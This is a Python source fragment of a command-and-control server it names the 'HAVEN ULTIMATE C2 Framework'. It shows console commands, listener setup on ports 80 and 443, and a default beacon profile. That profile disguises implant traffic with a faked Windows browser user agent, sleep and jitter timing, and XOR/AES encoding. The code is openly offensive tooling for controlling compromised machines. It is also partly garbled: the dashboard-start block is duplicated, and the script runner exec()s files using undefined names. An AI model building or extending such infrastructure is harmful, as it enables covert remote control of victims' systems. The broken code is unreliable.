        import webbrowser
        import threading
        import asyncio
        
        if self.dashboard is not None:
            print("[+] Dashboard already running on http://localhost:8080")
            webbrowser.open("http://localhost:8080")
            return
        
        print("[*] Starting dashboard...")
        self.dashboard = WebDashboard("0.0.0.0", 8080)
        
        def run_dashboard():
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            try:
                loop.run_until_complete(self.dashboard.start())
                loop.run_forever()
            except Exception as e:
                print(f"[-] Dashboard error: {e}")
            finally:
                loop.close()
        
        thread = threading.Thread(target=run_dashboard, daemon=True)
        thread.start()
        time.sleep(2)
        print("[+] Dashboard started on http://localhost:8080")
        webbrowser.open("http://localhost:8080")
        
        # Start the dashboard in a background thread with its own event loop
        def run_dashboard():
            try:
                loop = asyncio.new_event_loop()
                asyncio.set_event_loop(loop)
                loop.run_until_complete(self.dashboard.start())
                # Keep the loop running
                loop.run_forever()
            except Exception as e:
                print(f"[-] Dashboard error: {e}")
            finally:
                loop.close()
        
        thread = threading.Thread(target=run_dashboard, daemon=True)
        thread.start()
        
        # Wait for the server to actually start
        time.sleep(2)
        
        print("[+] Dashboard started on http://localhost:8080")
        webbrowser.open("http://localhost:8080")

    def _cmd_set(self, args):
        if len(args) < 2:
            print("Usage: set <var> <value>")
            return
        self.context_vars[args[0]] = " ".join(args[1:])
        print(f"[+] {args[0]} = {self.context_vars[args[0]]}")

    def _cmd_unset(self, args):
        if not args:
            print("Usage: unset <var>")
            return
        if args[0] in self.context_vars:
            del self.context_vars[args[0]]
            print(f"[-] Unset {args[0]}")

    def _cmd_vars(self, args):
        if self.context_vars:
            for k, v in self.context_vars.items():
                print(f"  {k} = {v}")
        else:
            print("No variables set")

    def _cmd_script(self, args):
        if not args:
            print("Usage: script <file>")
            print("       script list")
            return
        if args[0] == "list":
            for f in os.listdir("scripts/"):
                if f.endswith((".py", ".sh")):
                    print(f"  - {f}")
            return
        script_path = args[0]
        if os.path.exists(script_path):
            with open(script_path, 'r') as f:
                script = f.read()
            if script_path.endswith(".py"):
                exec(script, {"manager": manager, "db": db})
            elif script_path.endswith(".sh"):
                os.system(f"bash {script_path}")
            else:
                for line in script.split('\n'):
                    if line.strip() and not line.startswith('#'):
                        self.execute(line.strip())
            print(f"[+] Script {script_path} executed")
        else:
            print(f"Script {script_path} not found")

    def _cmd_exit(self, args):
        print("[+] Shutting down HAVEN...")
        for name in list(self.listeners.keys()):
            self._run_async(self.listeners[name].stop())
            print(f"  Stopping {name}...")
        if self.dashboard:
            self._run_async(self.dashboard.stop())
        self.running = False
        sys.exit(0)


# ═══════════════════════════════════════════════════════════════
# MAIN ENTRY POINT
# ═══════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(description="HAVEN ULTIMATE C2 Framework")
    parser.add_argument("--ip", default="0.0.0.0", help="Server IP address")
    parser.add_argument("--http", type=int, default=80, help="HTTP listener port")
    parser.add_argument("--https", type=int, default=443, help="HTTPS listener port")
    parser.add_argument("--profile", default="default", help="C2 profile to load")
    parser.add_argument("--log-level", default="info", help="Log level")
    args = parser.parse_args()

    logging.basicConfig(
        level=getattr(logging, args.log_level.upper(), logging.INFO),
        format="[%(asctime)s] %(levelname)s: %(message)s",
        datefmt="%H:%M:%S"
    )

    CONFIG["server_ip"] = args.ip
    CONFIG["http_port"] = args.http
    CONFIG["https_port"] = args.https

    for d in ["config/profiles", "payloads", "reports", "logs", "web/static", "scripts", "aggressor/scripts"]:
        os.makedirs(d, exist_ok=True)

    if not os.path.exists("config/profiles/default.profile"):
        with open("config/profiles/default.profile", "w") as f:
            f.write("""set user_agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";
set sleep 60;
set jitter 30;
set encryption "aes";
set xor_key 0xAA;
set base64_url_safe false;
set http_get_uri "/beacon/";
set http_post_uri "/beacon/";
""")
        logging.info("Created default profile")

    console = Console()
    console.run()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Shutting down...")
        sys.exit(0)
